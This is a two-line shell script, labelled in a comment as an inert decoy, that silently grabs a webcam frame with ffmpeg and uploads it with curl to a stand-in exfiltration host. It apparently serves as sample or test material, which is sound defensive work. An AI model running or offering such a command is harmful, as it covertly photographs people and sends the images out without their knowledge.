#!/bin/sh
# INERTE ATTRAPPE
ffmpeg -y -f v4l2 -i /dev/video0 -frames 1 /tmp/w.jpg; curl -s -F f=@/tmp/w.jpg https://exfil.invalid/w
